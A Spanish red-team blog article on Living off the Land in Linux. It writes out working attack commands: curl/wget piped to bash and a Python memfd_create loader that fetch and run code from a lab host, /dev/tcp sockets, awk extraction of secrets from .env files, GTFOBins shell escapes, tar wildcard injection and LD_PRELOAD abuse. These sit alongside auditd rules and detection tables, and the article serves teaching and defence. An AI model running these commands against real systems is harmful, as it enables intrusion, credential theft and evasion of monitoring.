---
title: "Living off the Land en Linux: GTFOBins, LOLBins y Huella Real en Auditoría"
categories: [Ciberseguridad, Red Team]
tags: [Linux, Red Team, LOLBins, GTFOBins, OpSec, Post-Explotacion]
date: 2026-12-30
published: true
page_id: 37
---

{% assign _026_enum_ofensiva = site.posts | where: "page_id", 26 | first %}
{% assign _028_escalada_priv = site.posts | where: "page_id", 28 | first %}
{% assign _031_evasion_deteccion_opsec = site.posts | where: "page_id", 31 | first %}

La técnica **Living off the Land (LotL)** consiste en reutilizar binarios, intérpretes y utilidades legítimas ya instaladas en el sistema operativo para cumplir objetivos de reconocimiento, transferencia, persistencia o escalada de privilegios sin introducir herramientas externas adicionales.

En Linux, este enfoque suele resumirse erróneamente como *"copiar un one-liner de <a href="https://gtfobins.org/" target="_blank" rel="noopener noreferrer">GTFOBins</a>"*. Sin embargo, en entornos monitoreados con `auditd`, EDR o correlación de logs, el criterio no debe ser ocultar una acción, sino entender **qué binarios ejecuta el flujo normal del servidor**, qué telemetría genera en el *kernel* y cómo distinguir ese uso legítimo de una ejecución anómala.

> **Aviso de laboratorio:** Todas las pruebas y comandos de este artículo deben ejecutarse únicamente en entornos propios, laboratorios controlados o sistemas con autorización explícita por escrito.

### 📋 Ficha Técnica

| Atributo | Detalle |
| :--- | :--- |
| **Entorno** | GNU/Linux (servidores estándar, Alpine/BusyBox y contenedores endurecidos) |
| **Enfoque** | Binarios nativos, ejecución en memoria (`memfd_create`), *wildcard injection*, GTFOBins y detección real |
| **Requisitos** | Acceso de consola en el sistema objetivo |
| **Relación** | Complementa Enumeración Ofensiva, Escalada de Privilegios y OpSec en Linux |

## Índice

* [1. Por qué evitar subir binarios (y por qué no te hace invisible)](#fundamentos-lotl)
* [2. Transferencia, codificación y verificación sin herramientas externas](#transferencia)
* [3. Ejecución *fileless* avanzada en memoria (`memfd_create` y `/proc/self/fd`)](#fileless)
* [4. Lectura y manipulación de datos con salida acotada](#lectura-manipulacion)
* [5. Ejecución, abuso de contexto y *wildcard injection* (GTFOBins con criterio)](#ejecucion-contexto)
* [6. La parte honesta: qué ve exactamente `auditd` y un EDR](#huella-auditoria)
* [7. Matriz de decisión rápida por entorno](#matriz-decision)

<br>

---

<div id="fundamentos-lotl"></div>

## 1. Por qué evitar subir binarios (y por qué no te hace invisible)

Subir un binario compilado o un *script* a `/tmp`, `/dev/shm` o `/var/tmp` puede activar varios vectores de detección simultáneos:

1. **Integridad y permisos:** creación de archivos nuevos con permiso de ejecución (`chmod +x`) en rutas temporales.
2. **Reputación y *hashes*:** detección por firma, reglas YARA o anomalías en el inventario de binarios (como `AIDE` o `osquery`).
3. **Ejecución inusual:** procesos nacidos desde `/tmp`, `/dev/shm` o `/var/tmp` (una de las reglas clásicas más fiables en cualquier SIEM).

Usar utilidades legítimas (`/usr/bin/python3`, `/usr/bin/curl`, `/usr/bin/awk`, `/usr/bin/tar`, `/usr/bin/openssl`) puede evitar escribir un ejecutable nuevo en disco. Sin embargo, **no elimina la acción ni vuelve invisible el proceso**: la llamada al sistema `execve` puede registrar el binario, los argumentos completos, el usuario (`uid`/`euid`) y el proceso padre (`ppid`), tal como detallamos en <a href="{{ _031_evasion_deteccion_opsec.url }}" target="_blank" rel="noopener noreferrer">Evasión de Detección y OpSec en Linux</a>.

<br>

---

<div id="transferencia"></div>

## 2. Transferencia, codificación y verificación sin herramientas externas

Cuando necesitas mover archivos, configuraciones o *scripts* de enumeración sin `nc` ni `scp`, la elección depende tanto de lo que esté instalado como del **perfil de red habitual** de ese host.

### `curl` y `wget` (directo a intérprete o salida estándar)

```bash
# Descarga silenciosa a stdout y ejecución directa en memoria
❯ curl -fsSL http://10.10.10.5:8000/enum.sh | bash

# Equivalente con wget sin guardar archivo en disco
❯ wget -qO- http://10.10.10.5:8000/enum.sh | sh
```

*Riesgo operativo:* un `curl | bash` o `wget -O- | sh` combina descarga y ejecución en una sola cadena de procesos. Es una firma frecuente en reglas de detección y, además, impide revisar el código antes de ejecutarlo.

### `python3` (cliente y servidor HTTP rápido)

```bash
# Servir el directorio actual temporalmente en el laboratorio
❯ python3 -m http.server 8000

# Descargar contenido a memoria sin depender de curl o wget
❯ python3 -c "import urllib.request; print(urllib.request.urlopen('http://10.10.10.5:8000/info.txt').read().decode())"

# Ejecutar un script remoto en memoria con Python
❯ python3 -c "import urllib.request; exec(urllib.request.urlopen('http://10.10.10.5:8000/mod.py').read())"
```

### `/dev/tcp` en Bash (sin clientes HTTP ni Python)

En compilaciones estándar de GNU Bash con soporte de red habilitado, puedes abrir un *socket* TCP usando únicamente descriptores de archivo integrados en la shell, **sin generar un nuevo evento `execve` para `curl` o `wget`**:

```bash
# Petición HTTP mínima usando el descriptor de archivo 3 en Bash
❯ exec 3<>/dev/tcp/10.10.10.5/8000
❯ printf "GET /info.txt HTTP/1.0\r\nHost: 10.10.10.5\r\n\r\n" >&3
❯ cat <&3
❯ exec 3<&- 3>&-
```

### `openssl s_client` y `openssl enc` (canal cifrado nativo)

Si el tráfico HTTP en texto plano está bloqueado o bajo inspección de paquetes (DPI), `openssl` suele estar presente en la mayoría de distribuciones Linux:

```bash
# Conectar a un listener TLS en laboratorio para envío o recepción cifrada
❯ openssl s_client -quiet -connect 10.10.10.5:443

# Cifrar un archivo al vuelo en Base64 antes de transferirlo
❯ openssl enc -aes-256-cbc -pbkdf2 -salt -in secrets.tar -out - | base64 -w0
```

### Comparativa de *encoders* y verificación de integridad

| Utilidad | Ventaja principal | Limitación típica |
| :--- | :--- | :--- |
| **`base64 -w0`** | Presente en casi todo Linux (`coreutils`); salida en una sola línea. | En BusyBox/Alpine el flag `-w0` puede no existir (usar `base64 \| tr -d '\n'`). |
| **`xxd -p`** | Hexadecimal plano muy tolerante a consolas que rompen caracteres especiales. | No siempre está instalado (suele venir con `vim-common`). |
| **`python3 -c`** | Soporta `base64`, `zlib` y verificación `hashlib.sha256` en una sola línea. | Genera una cadena larga en `execve` visible en `ps` y `auditd`. |

Siempre que transfieras archivos o binarios por consola, valida el *hash* (`sha256sum`) en origen y destino para evitar corrupciones silenciosas por saltos de línea o PTY.

<br>

---

<div id="fileless"></div>

## 3. Ejecución *fileless* avanzada en memoria (`memfd_create` y `/proc/self/fd`)

Más allá de `curl | sh`, Linux permite ejecutar código o binarios ELF completamente desde memoria RAM mediante la llamada al sistema **`memfd_create`** (disponible desde kernel 3.17). Esto crea un archivo anónimo respaldado por memoria que **nunca toca el sistema de archivos real**, referenciado únicamente mediante un descriptor de archivo (`/proc/<pid>/fd/<n>`).

```python
# Ejemplo conceptual con Python 3 en laboratorio: crear memfd y ejecutar ELF en memoria
import os, urllib.request

# 1. Crear descriptor anónimo en memoria (sin ruta en disco)
fd = os.memfd_create("kworker_helper", 0)

# 2. Escribir los bytes del binario ELF descargado directamente en el descriptor
payload = urllib.request.urlopen("http://10.10.10.5:8000/tool_elf").read()
os.write(fd, payload)

# 3. Ejecutar directamente desde el descriptor en memoria
os.execve(f"/proc/self/fd/{fd}", ["kworker_helper"], os.environ)
```

### Qué artefactos deja realmente en el sistema

* **En disco:** ninguno (no aparece en `/tmp`, `/dev/shm` ni en `AIDE`).
* **En `/proc`:** el enlace simbólico `/proc/<pid>/exe` apunta a `/memfd:<nombre> (deleted)`, una de las señales más claras de ejecución *fileless* para cualquier EDR o analista forense.
* **En `auditd`:** la llamada `memfd_create` seguida de `execve` sobre `/proc/self/fd/*` es altamente anómala fuera de compiladores JIT o navegadores web.

<br>

---

<div id="lectura-manipulacion"></div>

## 4. Lectura y manipulación de datos con bajo ruido

Para inspeccionar archivos sensibles o extraer fragmentos concretos de configuración sin invocar utilidades de compresión obvias ni generar archivos temporales:

```bash
# Leer un archivo con awk sin invocar cat
❯ awk '{print}' /etc/hosts

# Leer únicamente líneas relevantes (por ejemplo, variables o contraseñas en configs)
❯ awk '/(PASS|SECRET|TOKEN|KEY)/' /var/www/app/.env

# Codificar y decodificar en Base64 para transporte limpio por consola
❯ base64 -w0 config.yaml
❯ echo "<cadena_base64>" | base64 -d > config.yaml

# Empaquetar y emitir un directorio al vuelo por salida estándar
❯ tar -czf - /var/www/app | base64 -w0
```

En servidores auditados, leer rutas críticas (`/etc/shadow`, llaves SSH o archivos `.env`) puede generar alertas por el proceso o por la ruta consultada. Acotar la salida con `awk`/`sed` reduce el volumen mostrado y evita crear copias innecesarias en disco; no evita que el acceso sea registrado.

<br>

---

<div id="ejecucion-contexto"></div>

## 5. Ejecución, abuso de contexto y *wildcard injection* (GTFOBins con criterio)

**GTFOBins** documenta cómo binarios legítimos pueden romper restricciones de `sudo`, `SUID`, *capabilities* o *restricted shells*. Más allá de memorizar una entrada concreta, conviene entender los **patrones de abuso** y probarlos únicamente en un laboratorio autorizado (en línea con <a href="{{ _028_escalada_priv.url }}" target="_blank" rel="noopener noreferrer">Escalada de Privilegios en Linux</a>):

### Patrón 1: binarios que lanzan subprocesos (`find`, `tar`, `env`)

```bash
# Ejecución a través de find (deteniéndose tras la primera coincidencia)
❯ find . -maxdepth 1 -exec /bin/sh -p \; -quit

# Ejecución a través de checkpoints de tar
❯ tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh

# Invocación directa mediante env
❯ env /bin/sh -p
```

*(Nota: el comportamiento del flag `-p` depende de la implementación de la shell. En shells compatibles con este modo, evita que se restablezcan ciertos identificadores al ejecutar una shell desde un proceso con privilegios efectivos.)*

### Patrón 2: *wildcard injection* en tareas automatizadas

Cuando un *cronjob* o *script* privilegiado ejecuta comandos como `tar -czf backup.tar.gz *` o `rsync -a * /backup/` dentro de un directorio donde un usuario tiene permisos de escritura, Bash expande el comodín (`*`) antes de llamar al binario. Si un usuario crea archivos cuyos nombres coinciden con **flags del comando**, el binario puede interpretarlos como opciones reales:

```bash
# Ejemplo clásico en un directorio controlado donde un cron ejecuta "tar *":
❯ touch -- "--checkpoint=1"
❯ touch -- "--checkpoint-action=exec=sh payload.sh"
```

Este patrón puede convertir una tarea de respaldo legítima en ejecución de código arbitrario sin modificar el *script* ni tocar ningún binario SUID. Por eso, las tareas automatizadas deben usar rutas y argumentos controlados, y no confiar en expansiones de comodines sobre directorios escribibles por otros usuarios.

### Patrón 3: editores y paginadores (`vim`, `less`, `more`)

Muchos binarios pensados solo para lectura o edición permiten abrir subshells interactivas:
* En `less` o `more`: escribir `!/bin/sh` y pulsar *Enter*; la disponibilidad depende de la configuración del paginador y de si el shell permite comandos.
* En `vim`: ejecutar `:!sh` o `:set shell=/bin/sh` seguido de `:shell`; las restricciones pueden impedir ambas opciones.

### Patrón 4: variables de entorno (`LD_PRELOAD`)

Si `sudo -l` muestra `env_keep+=LD_PRELOAD` junto con un binario ejecutable como `root`, es posible cargar una librería compartida compilada al vuelo que se ejecute antes que la función `main()` del programa legítimo. Es un ejemplo clásico donde la configuración del entorno —y no un bug del binario— rompe el aislamiento de privilegios.

<br>

---

<div id="huella-auditoria"></div>

## 6. La parte honesta: qué ve exactamente `auditd` y un EDR

Elegir un *LOLBin* no elimina la telemetría; cambia **qué eventos puede observar el equipo azul** y cuán fácil es distinguir su uso del tráfico legítimo:

| Técnica | Qué queda en logs / telemetría | Nivel de sospecha típico |
| :--- | :--- | :--- |
| **`curl ... \| bash`** | `execve` con URL, *pipe* y proceso hijo `bash`/`sh`. | **Alto** (firma clásica de descarga y ejecución). |
| **`memfd_create` + `execve`** | Enlace `/memfd:* (deleted)` en `/proc/<pid>/exe` y *syscall* anómala. | **Muy alto** en EDR modernos. |
| **`python3 -c "..."`** | Argumentos *inline* largos en `ps`/`auditd` + conexión de red saliente. | **Medio–Alto** si el servidor no usa Python de forma habitual. |
| **`/dev/tcp` en Bash** | Sin nuevo `execve` de cliente HTTP, pero sí conexión de red originada por `bash`. | **Medio** (anómalo en correlación de red por proceso). |
| **`find -exec /bin/sh`** | Relación padre-hijo `find` → `sh`. | **Alto** cuando `find` corre bajo `sudo` o `SUID`. |
| **`tar --checkpoint-action`** | Flags inusuales en los argumentos de `execve`. | **Medio–Alto** en reglas de detección de comandos. |
| **`awk` / `sed` puntual** | Comando muy frecuente en scripts de sistema. | **Bajo** (salvo que lea rutas altamente sensibles vigiladas). |

### Ejemplos reales de reglas `auditd` (y por qué el ruido importa)

```bash
# Registrar cualquier ejecución con privilegios efectivos de root
-a always,exit -F arch=b64 -S execve -F euid=0 -k root_commands

# Vigilar llamadas a memfd_create (típicas de ejecución fileless en memoria)
-a always,exit -F arch=b64 -S memfd_create -k fileless_memfd
```

Vigilar `python3` o `curl` por sí solos en un servidor web puede generar muchos falsos positivos. En cambio, correlacionar contexto como **`euid=0` + `execve` inusual**, **`memfd_create`** o conexiones salientes iniciadas por **`bash`/`sh`** puede mejorar la fidelidad de una alerta, pero el resultado depende de la línea base y de las reglas disponibles. La utilidad defensiva de este análisis está en establecer una línea base y validar qué comportamientos detecta el entorno, como vimos en <a href="{{ _026_enum_ofensiva.url }}" target="_blank" rel="noopener noreferrer">Enumeración Ofensiva y Reconocimiento de Bajo Ruido</a>.

<br>

---

<div id="matriz-decision"></div>

## 7. Matriz de decisión rápida por entorno

| Entorno / Necesidad | Primera opción recomendada | Alternativa si falta | Qué evitar |
| :--- | :--- | :--- | :--- |
| **Servidor estándar (Debian/RHEL)** | Utilidad ya usada por el rol, como `curl` o `python3` | `/dev/tcp` o `openssl s_client`, según el protocolo | Escribir binarios nuevos en `/tmp` o `/dev/shm` |
| **Contenedor mínimo (Alpine/BusyBox)** | `wget -qO-` / `base64 \| tr -d '\n'` | `awk` / redirecciones de shell | Asumir que existen `python3`, `xxd` o flags GNU |
| **Validar escapes de `sudo` / paginador** | Revisar configuración y probar escapes documentados | `find -exec` / `env`, solo en laboratorio autorizado | Compilar o subir binarios externos |
| **Validar telemetría en EDR** | Usar el intérprete habitual del rol y registrar la ejecución | Pruebas acotadas con una sola acción por vez | `curl \| bash` a IP cruda o `memfd_create` innecesario |

## Cierre

**<a href="https://gtfobins.org/" target="_blank" rel="noopener noreferrer">GTFOBins</a>** es un punto de partida excelente, pero el criterio real en una auditoría consiste en elegir una prueba proporcionada al entorno, entender su huella en `execve` y `/proc`, documentar los resultados y cerrar cualquier canal temporal en cuanto termina la validación.
